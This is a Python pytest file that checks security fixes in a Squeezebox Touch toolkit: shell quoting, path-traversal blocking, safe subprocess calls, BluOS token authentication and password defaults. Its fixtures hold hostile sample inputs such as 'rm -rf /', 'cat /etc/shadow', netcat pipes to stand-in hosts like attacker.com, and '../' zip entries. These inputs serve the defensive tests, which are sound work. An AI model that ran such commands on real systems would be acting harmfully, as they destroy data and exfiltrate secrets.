"""Security vector tests for Squeezebox Touch project.

Verifies that security fixes in the codebase actually work:
- Shell injection protection in deployer.py (shlex.quote usage)
- Path traversal protection in firmware_extractor.py and cramfs_builder.py
- Command injection protection in device_connector.py
- BluOS HTTP authentication enforcement
- Password security (no hardcoded defaults)

Related: GitHub issue #90
"""

from __future__ import annotations

import io
import os
import shlex
import tempfile
import zipfile
from http.server import HTTPServer
from pathlib import Path
from unittest.mock import MagicMock, patch, call

import pytest

from tools.deployer import (
    SSHConfig,
    DeployTarget,
    run_ssh_command,
    read_remote_file,
    backup_config,
    rollback_config,
    deploy_config,
)
from tools.device_connector import DeviceConfig, DeviceConnection
from tools.firmware_extractor import extract_firmware_bin
from tools.cramfs_builder import build_rootfs_tree, RootFSEntry
from tools.bluos_facade import BluOSHTTPServer, BluOSAPIHandler


# ---------------------------------------------------------------------------
# Fixtures
# ---------------------------------------------------------------------------

@pytest.fixture
def ssh_config():
    """SSH config that won't accidentally hit a real device."""
    return SSHConfig(host="127.0.0.1", port=2222, password="test")


@pytest.fixture
def malicious_paths():
    """Collection of paths containing shell metacharacters."""
    return [
        "/tmp/foo; rm -rf /",
        "/tmp/foo && cat /etc/shadow",
        "/tmp/foo | nc attacker.com 4444",
        "/tmp/$(whoami)/config",
        "/tmp/`id`/config",
        "/tmp/foo'bar",
        '/tmp/foo"bar',
        "/tmp/foo bar",
        "/tmp/$HOME/config",
        "/tmp/foo\nbar",
    ]


# =========================================================================
# 1. Shell injection tests for deployer.py
# =========================================================================

class TestDeployerShellInjection:
    """Verify that deployer functions properly quote paths via shlex.quote."""

    @patch("tools.deployer.subprocess.run")
    def test_read_remote_file_quotes_path(self, mock_run, ssh_config):
        """read_remote_file must shlex.quote the path argument."""
        mock_run.return_value = MagicMock(stdout="content", stderr="", returncode=0)
        malicious = "/tmp/foo; rm -rf /"

        read_remote_file(ssh_config, malicious)

        # The last positional arg to subprocess.run is the full arg list.
        # The final element is the remote command string.
        args_list = mock_run.call_args[0][0]
        remote_cmd = args_list[-1]
        expected_quoted = shlex.quote(malicious)
        assert expected_quoted in remote_cmd, (
            f"Path was not shlex.quoted in command: {remote_cmd}"
        )

    @patch("tools.deployer.subprocess.run")
    def test_read_remote_file_quotes_pipe_metachar(self, mock_run, ssh_config):
        """Pipe metacharacter in path must be neutralised."""
        mock_run.return_value = MagicMock(stdout="", stderr="", returncode=0)
        path = "/tmp/foo | nc evil.com 4444"

        read_remote_file(ssh_config, path)

        remote_cmd = mock_run.call_args[0][0][-1]
        # The pipe should be inside quotes, not interpreted as a shell pipe
        assert "|" not in remote_cmd.replace(shlex.quote(path), ""), (
            "Pipe character leaked outside of quoted path"
        )

    @patch("tools.deployer.subprocess.run")
    def test_backup_config_quotes_both_paths(self, mock_run, ssh_config):
        """backup_config must shlex.quote both source and destination."""
        mock_run.return_value = MagicMock(stdout="", stderr="", returncode=0)
        malicious = "/etc/foo; rm -rf /"

        backup_config(ssh_config, malicious)

        remote_cmd = mock_run.call_args[0][0][-1]
        # Both the original path and the .bak path should be quoted
        assert shlex.quote(malicious) in remote_cmd
        assert shlex.quote(f"{malicious}.bak") in remote_cmd

    @patch("tools.deployer.subprocess.run")
    def test_rollback_config_quotes_both_paths(self, mock_run, ssh_config):
        """rollback_config must shlex.quote both backup and target paths."""
        mock_run.return_value = MagicMock(stdout="", stderr="", returncode=0)
        malicious = "/etc/foo && cat /etc/shadow"

        rollback_config(ssh_config, malicious)

        remote_cmd = mock_run.call_args[0][0][-1]
        assert shlex.quote(f"{malicious}.bak") in remote_cmd
        assert shlex.quote(malicious) in remote_cmd

    @patch("tools.deployer.subprocess.run")
    def test_deploy_config_quotes_remote_path(self, mock_run, ssh_config):
        """deploy_config must shlex.quote the remote_path in write and chmod."""
        mock_run.return_value = MagicMock(stdout="", stderr="", returncode=0)
        malicious_path = "/etc/$(whoami).conf"
        target = DeployTarget(
            name="test",
            local_content="safe content",
            remote_path=malicious_path,
        )

        deploy_config(ssh_config, target)

        # Collect all remote commands sent via subprocess.run
        all_cmds = [c[0][0][-1] for c in mock_run.call_args_list]
        quoted = shlex.quote(malicious_path)
        # The write command and chmod command should both use the quoted path
        write_cmds = [c for c in all_cmds if ">" in c or "printf" in c]
        chmod_cmds = [c for c in all_cmds if "chmod" in c]
        for cmd in write_cmds:
            assert quoted in cmd, f"Write command has unquoted path: {cmd}"
        for cmd in chmod_cmds:
            assert quoted in cmd, f"Chmod command has unquoted path: {cmd}"

    @patch("tools.deployer.subprocess.run")
    def test_deploy_config_rejects_malicious_service_name(self, mock_run, ssh_config):
        """deploy_config must reject service names with shell metacharacters."""
        mock_run.return_value = MagicMock(stdout="", stderr="", returncode=0)
        target = DeployTarget(
            name="test",
            local_content="content",
            remote_path="/etc/test.conf",
            service_to_restart="alsactl; rm -rf /",
        )

        result = deploy_config(ssh_config, target)
        assert not result.success
        assert "Invalid service name" in (result.error or "")

    @patch("tools.deployer.subprocess.run")
    def test_all_malicious_paths_are_quoted(self, mock_run, ssh_config, malicious_paths):
        """Every malicious path variant must be properly shlex.quoted."""
        mock_run.return_value = MagicMock(stdout="", stderr="", returncode=0)

        for path in malicious_paths:
            read_remote_file(ssh_config, path)
            remote_cmd = mock_run.call_args[0][0][-1]
            quoted = shlex.quote(path)
            assert quoted in remote_cmd, (
                f"Path {path!r} was not properly quoted in: {remote_cmd}"
            )


# =========================================================================
# 2. Path traversal tests
# =========================================================================

class TestPathTraversal:
    """Verify that path traversal attempts are handled safely."""

    def test_firmware_extractor_traversal_in_zip(self, tmp_path):
        """extract_firmware_bin uses zipfile.extractall which resolves paths
        relative to output_dir. Verify that a zip entry with ../ does not
        escape the output directory."""
        # Build a minimal valid firmware zip with a traversal filename
        output_dir = tmp_path / "extracted"
        output_dir.mkdir()

        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            zf.writestr("zImage", b"kernel")
            zf.writestr("root.cramfs", b"rootfs")
            zf.writestr("jive.version", "7.8.0\n")
            zf.writestr("board.version", "fab4")
            zf.writestr("upgrade.md5", "abc123  zImage")
            # Add a traversal attempt
            zf.writestr("../../../tmp/evil.txt", "pwned")

        bin_path = tmp_path / "firmware.bin"
        bin_path.write_bytes(buf.getvalue())

        extract_firmware_bin(str(bin_path), str(output_dir))

        # The traversal file must NOT appear outside output_dir
        evil_outside = tmp_path / "tmp" / "evil.txt"
        assert not evil_outside.exists(), (
            "Path traversal escaped the output directory!"
        )

    def test_cramfs_builder_rejects_traversal_entries(self, tmp_path):
        """build_rootfs_tree with ../ in entry paths should not write
        outside the output directory."""
        output_dir = tmp_path / "rootfs"
        entries = [
            RootFSEntry(
                path="../../../tmp/evil.txt",
                content=b"pwned",
                mode=0o644,
                is_dir=False,
            ),
        ]

        # Depending on implementation, this may raise or silently
        # contain the file. Either way, nothing should appear outside.
        try:
            build_rootfs_tree(entries, str(output_dir))
        except (ValueError, OSError):
            pass  # Acceptable: raising on traversal attempt

        evil_outside = tmp_path / "tmp" / "evil.txt"
        assert not evil_outside.exists(), (
            "CramFS builder path traversal escaped output directory!"
        )

    def test_cramfs_builder_normal_paths_work(self, tmp_path):
        """Verify that normal (non-traversal) paths work correctly."""
        output_dir = tmp_path / "rootfs"
        entries = [
            RootFSEntry(path="etc", content=None, mode=0o755, is_dir=True),
            RootFSEntry(
                path="etc/config.conf",
                content=b"safe=yes\n",
                mode=0o644,
                is_dir=False,
            ),
        ]

        result = build_rootfs_tree(entries, str(output_dir))
        assert (Path(result) / "etc" / "config.conf").exists()


# =========================================================================
# 3. Command injection tests for device_connector.py
# =========================================================================

class TestDeviceConnectorInjection:
    """Verify that DeviceConnection handles malicious inputs safely."""

    def test_malicious_hostname_in_ssh_args(self):
        """A hostname with shell metacharacters should appear as a single
        argument in the SSH command list (not interpreted by shell)."""
        config = DeviceConfig(host="192.168.1.1; rm -rf /")
        conn = DeviceConnection(config)
        args = conn._build_ssh_args()

        # The hostname is embedded in user@host, which should be a single
        # list element -- subprocess.run with a list does not invoke shell
        user_host = f"{config.user}@{config.host}"
        assert user_host in args, (
            "user@host not found as a single element in args list"
        )
        # Verify it's a list (not a string), so subprocess won't shell-expand
        assert isinstance(args, list)

    @patch("tools.device_connector.subprocess.run")
    def test_run_command_uses_list_args(self, mock_run):
        """run_command must pass arguments as a list to subprocess.run,
        preventing shell injection via the command string."""
        mock_run.return_value = MagicMock(stdout="", stderr="", returncode=0)
        config = DeviceConfig(host="192.168.1.100")
        conn = DeviceConnection(config)

        conn.run_command("uname -r")

        # subprocess.run should receive a list, not a string
        call_args = mock_run.call_args[0][0]
        assert isinstance(call_args, list), (
            "subprocess.run called with string instead of list -- shell injection risk"
        )

    @patch("tools.device_connector.subprocess.run")
    def test_run_command_does_not_use_shell_true(self, mock_run):
        """run_command must not pass shell=True to subprocess.run."""
        mock_run.return_value = MagicMock(stdout="", stderr="", returncode=0)
        config = DeviceConfig(host="192.168.1.100")
        conn = DeviceConnection(config)

        conn.run_command("cat /etc/passwd")

        kwargs = mock_run.call_args[1] if mock_run.call_args[1] else {}
        assert kwargs.get("shell") is not True, (
            "subprocess.run called with shell=True -- command injection risk"
        )

    @patch("tools.device_connector.subprocess.run")
    def test_malicious_command_stays_as_single_arg(self, mock_run):
        """Even if a malicious command string is passed, it should be
        appended as a single element (SSH will run it remotely)."""
        mock_run.return_value = MagicMock(stdout="", stderr="", returncode=0)
        config = DeviceConfig(host="192.168.1.100")
        conn = DeviceConnection(config)

        malicious_cmd = "cat /etc/passwd; rm -rf /"
        conn.run_command(malicious_cmd)

        call_args = mock_run.call_args[0][0]
        # The malicious command should be the last single element
        assert call_args[-1] == malicious_cmd
        # And the list should have discrete SSH args before it
        assert "ssh" == call_args[0]


# =========================================================================
# 4. BluOS HTTP authentication tests
# =========================================================================

class TestBluOSAuthentication:
    """Verify that BluOSAPIHandler returns 401 without a valid token."""

    def _make_server(self, auth_token="secret-token-123", auth_disabled=False):
        """Create a BluOSHTTPServer bound to a random port."""
        server = BluOSHTTPServer(
            ("127.0.0.1", 0),
            BluOSAPIHandler,
            auth_token=auth_token,
            auth_disabled=auth_disabled,
            allowed_hosts=[],  # No hosts allowed without token
        )
        return server

    def test_request_without_token_returns_401(self):
        """A request with no auth token should get 401."""
        server = self._make_server()
        try:
            import http.client
            port = server.server_address[1]

            # Handle one request in a thread
            import threading
            t = threading.Thread(target=server.handle_request, daemon=True)
            t.start()

            conn = http.client.HTTPConnection("127.0.0.1", port, timeout=5)
            conn.request("GET", "/Status")
            resp = conn.getresponse()
            assert resp.status == 401, (
                f"Expected 401 without token, got {resp.status}"
            )
            conn.close()
            t.join(timeout=5)
        finally:
            server.server_close()

    def test_request_with_valid_bearer_token_passes(self):
        """A request with a valid Bearer token should get 200."""
        token = "my-valid-token"
        server = self._make_server(auth_token=token)
        # Attach required attributes for the handler
        server.status = None
        server.lms_client = None
        try:
            import http.client
            import threading
            port = server.server_address[1]

            t = threading.Thread(target=server.handle_request, daemon=True)
            t.start()

            conn = http.client.HTTPConnection("127.0.0.1", port, timeout=5)
            conn.request(
                "GET", "/Status",
                headers={"Authorization": f"Bearer {token}"},
            )
            resp = conn.getresponse()
            # Should be 200 (or at least not 401)
            assert resp.status != 401, (
                f"Got 401 despite valid token"
            )
            conn.close()
            t.join(timeout=5)
        finally:
            server.server_close()

    def test_request_with_wrong_token_returns_401(self):
        """A request with an incorrect token should get 401."""
        server = self._make_server(auth_token="correct-token")
        try:
            import http.client
            import threading
            port = server.server_address[1]

            t = threading.Thread(target=server.handle_request, daemon=True)
            t.start()

            conn = http.client.HTTPConnection("127.0.0.1", port, timeout=5)
            conn.request(
                "GET", "/Status",
                headers={"Authorization": "Bearer wrong-token"},
            )
            resp = conn.getresponse()
            assert resp.status == 401, (
                f"Expected 401 with wrong token, got {resp.status}"
            )
            conn.close()
            t.join(timeout=5)
        finally:
            server.server_close()

    def test_query_param_token_passes(self):
        """A request with a valid ?token= query parameter should pass."""
        token = "query-token-abc"
        server = self._make_server(auth_token=token)
        server.status = None
        server.lms_client = None
        try:
            import http.client
            import threading
            port = server.server_address[1]

            t = threading.Thread(target=server.handle_request, daemon=True)
            t.start()

            conn = http.client.HTTPConnection("127.0.0.1", port, timeout=5)
            conn.request("GET", f"/Status?token={token}")
            resp = conn.getresponse()
            assert resp.status != 401, (
                f"Got 401 despite valid query token"
            )
            conn.close()
            t.join(timeout=5)
        finally:
            server.server_close()


# =========================================================================
# 5. Password security tests
# =========================================================================

class TestPasswordSecurity:
    """Verify that passwords are not hardcoded and env var fallback works."""

    def test_device_config_default_password_is_not_hardcoded(self):
        """DeviceConfig.password must default to None (not '1234')."""
        with patch.dict(os.environ, {}, clear=True):
            # Remove SQUEEZEBOX_SSH_PASSWORD if present
            os.environ.pop("SQUEEZEBOX_SSH_PASSWORD", None)
            config = DeviceConfig(host="192.168.1.100")
            assert config.password is None or config.password == "", (
                f"Default password should be None or empty, got {config.password!r}"
            )
            assert config.password != "1234", (
                "Default password must NOT be the well-known '1234'"
            )

    def test_ssh_config_default_password_is_none(self):
        """SSHConfig.password must default to None, not '1234'."""
        with patch.dict(os.environ, {}, clear=True):
            os.environ.pop("SQUEEZEBOX_SSH_PASSWORD", None)
            config = SSHConfig(host="192.168.1.100")
            assert config.password is None, (
                f"Default password should be None, got {config.password!r}"
            )

    def test_device_config_env_var_override(self):
        """DeviceConfig should pick up SQUEEZEBOX_SSH_PASSWORD from env."""
        with patch.dict(os.environ, {"SQUEEZEBOX_SSH_PASSWORD": "env-secret"}):
            config = DeviceConfig(host="192.168.1.100")
            assert config.password == "env-secret"

    def test_ssh_config_env_var_override(self):
        """SSHConfig should pick up SQUEEZEBOX_SSH_PASSWORD from env."""
        with patch.dict(os.environ, {"SQUEEZEBOX_SSH_PASSWORD": "env-secret"}):
            config = SSHConfig(host="192.168.1.100")
            assert config.password == "env-secret"

    def test_explicit_password_takes_precedence(self):
        """An explicitly provided password should not be overridden by env."""
        with patch.dict(os.environ, {"SQUEEZEBOX_SSH_PASSWORD": "env-secret"}):
            config = DeviceConfig(host="192.168.1.100", password="explicit")
            assert config.password == "explicit"
